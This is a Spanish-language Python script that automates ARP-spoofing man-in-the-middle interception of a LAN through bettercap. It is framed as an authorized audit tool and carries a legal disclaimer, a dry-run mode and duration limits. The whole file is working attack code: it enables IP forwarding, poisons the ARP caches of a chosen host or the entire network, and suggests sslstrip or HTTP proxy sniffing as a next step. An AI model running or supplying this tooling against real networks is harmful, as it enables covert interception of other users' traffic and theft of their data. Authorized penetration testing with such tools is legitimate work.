#!/usr/bin/env python3
"""Auditoría MITM acotada: envenenamiento ARP con bettercap en red propia.

AVISO LEGAL: interceptar tráfico de una red que no es tuya o sin autorización
expresa del titular es ilegal en España (arts. 197 CP y LSSI 34/2002). Este
modo envía ARP replies falsos a la LAN: afecta a los equipos objetivo y es
visible para sus usuarios. Úsalo sólo en red propia o autorizada.
"""

from i18n import t
import argparse
import os
import re
import shutil
import subprocess
import sys
import time

IFACE = re.compile(r"[A-Za-z0-9_.-]+\Z")
IP = re.compile(r"(?:\d{1,3}\.){3}\d{1,3}\Z")


def validar_ip(valor, nombre):
    if not IP.fullmatch(valor) or any(int(o) > 255 for o in valor.split(".")):
        raise ValueError((t('mitm.validar_ip.invalid_ipv4', '{value} no es una IPv4 válida: {detail}', value=nombre, detail=valor)))
    return valor


def validar_interfaz(valor):
    if not IFACE.fullmatch(valor):
        raise ValueError((t('mitm.validar_interfaz.invalid_interface', 'interfaz inválida: {value}', value=valor)))
    return valor


def mejor_gateway():
    """Gateway principal según la tabla de enrutado del sistema."""
    salida = subprocess.run(["ip", "-4", "route", "show", "default"],
                            capture_output=True, timeout=10, check=False)
    texto = salida.stdout.decode(errors="replace")
    m = re.search(r"default via (\d+(?:\.\d+){3})", texto)
    return m.group(1) if m else None


def mitm_arp(interfaz, objetivo, gateway, segundos, seco, solo_objetivos=False):
    """Envenenamiento ARP acotado con bettercap (bidireccional o sólo objetivos)."""
    interfaz = validar_interfaz(interfaz)
    if objetivo:
        objetivo = validar_ip(objetivo, "--objetivo")
    if gateway:
        gateway = validar_ip(gateway, "--gateway")
    if gateway is None and not solo_objetivos:
        gateway = mejor_gateway()
    if not gateway and not solo_objetivos:
        raise ValueError((t('mitm.mitm_arp.missing_gateway', 'no hay gateway por defecto; indica --gateway o usa --sin-gateway')))
    if not 10 <= segundos <= 3600:
        raise ValueError((t('mitm.mitm_arp.invalid_duration', '--segundos debe estar entre 10 y 3600')))
    destino = objetivo or (t('mitm.mitm_arp.entire_lan', 'toda la LAN'))
    modo = (t('mitm.mitm_arp.no_gateway_mode', 'entre objetivos (sin tocar el gateway)')) if solo_objetivos else (t('mitm.mitm_arp.gateway_mode', 'vía gateway {value}', value=gateway))
    if seco:
        print(('Plan: ' + t('mitm.mitm_arp.plan', 'bettercap arp-spoof {value} {detail} hacia {extra} durante {context}s; el tráfico de {item} pasa por esta máquina (MITM)', value=interfaz, detail=modo, extra=destino, context=segundos, item=destino)))
        return 0
    if os.geteuid() != 0:
        raise ValueError((t('mitm.mitm_arp.root_required', 'requiere sudo (ARP spoofing e ip_forward)')))
    bettercap = shutil.which("bettercap")
    if not bettercap:
        raise FileNotFoundError((t('mitm.mitm_arp.missing_tool', 'falta bettercap (apt install bettercap)')))

    ruta_fwd = "/proc/sys/net/ipv4/ip_forward"
    with open(ruta_fwd, encoding="ascii") as f:
        fwd_original = f.read().strip()
    caplet = (f"set arp.spoof.fullduplex true; set arp.spoof.only "
              f"{'true' if solo_objetivos else 'false'}; "
              f"set arp.spoof.targets {objetivo or ''}; arp.spoof on; "
              f"sleep {segundos}; quit")
    orden = [bettercap, "-iface", interfaz, "-silent", "-caplet", "/dev/null"]
    if gateway:
        orden += ["-gateway-override", gateway]
    orden += ["-eval", caplet]
    print(('[i] ' + t('mitm.mitm_arp.forwarding', 'ip_forward={value} (se restaura al terminar)', value=fwd_original)))
    with open(ruta_fwd, "w", encoding="ascii") as f:
        f.write("1\n")
    inicio = time.monotonic()
    try:
        proceso = subprocess.run(orden, capture_output=True,
                                 timeout=segundos + 90, check=False)
        codigo = proceso.returncode
    finally:
        with open(ruta_fwd, "w", encoding="ascii") as f:
            f.write(fwd_original + "\n")
    resumen = (proceso.stdout.decode(errors="replace") +
               proceso.stderr.decode(errors="replace"))
    dur = int(time.monotonic() - inicio)
    if codigo != 0:
        print((t('mitm.mitm_arp.inconclusive', 'bettercap terminó con código {value}; MITM inconcluyente', value=codigo)))
        print(resumen[-400:])
        return 3
    print((t('mitm.mitm_arp.completed', 'MITM ARP completado sobre {value} ({detail} → {extra}) durante {context}s; ip_forward restaurado a {item}', value=interfaz, detail=modo, extra=destino, context=dur, item=fwd_original)))
    print((t('mitm.mitm_arp.next_step', 'Siguiente paso opcional: sniff de protocolos en claro con bettercap http.proxy o sslstrip en la misma sesión')))
    return 0


def main():
    parser = argparse.ArgumentParser(description=t('mitm.main.description', 'Auditoría MITM acotada: envenenamiento ARP con bettercap en red propia.{newline}{newline}AVISO LEGAL: interceptar tráfico de una red que no es tuya o sin autorización{newline}expresa del titular es ilegal en España (arts. 197 CP y LSSI 34/2002). Este{newline}modo envía ARP replies falsos a la LAN: afecta a los equipos objetivo y es{newline}visible para sus usuarios. Úsalo sólo en red propia o autorizada.{newline}', newline='\n'))
    sub = parser.add_subparsers(dest="accion", required=True)
    p = sub.add_parser("mitm-arp")
    p.add_argument("--interfaz", required=True)
    p.add_argument("--objetivo", help=(t('mitm.main.target_help', 'IPv4 del equipo objetivo (vacío = toda la LAN)')))
    p.add_argument("--gateway", help=(t('mitm.main.gateway_help', 'IPv4 del gateway (por defecto, el por defecto del sistema)')))
    p.add_argument("--segundos", type=int, default=60)
    p.add_argument("--sin-gateway", action="store_true",
                   help=(t('mitm.main.no_gateway_help', 'no envenenar hacia el gateway (sólo objetivo↔objetivo)')))
    p.add_argument("--dry-run", action="store_true")
    args = parser.parse_args()
    try:
        if args.accion == "mitm-arp":
            return mitm_arp(args.interfaz, args.objetivo, args.gateway,
                            args.segundos, args.dry_run, args.sin_gateway)
    except (OSError, ValueError, subprocess.TimeoutExpired) as exc:
        parser.error(str(exc))


if __name__ == "__main__":
    sys.exit(main())
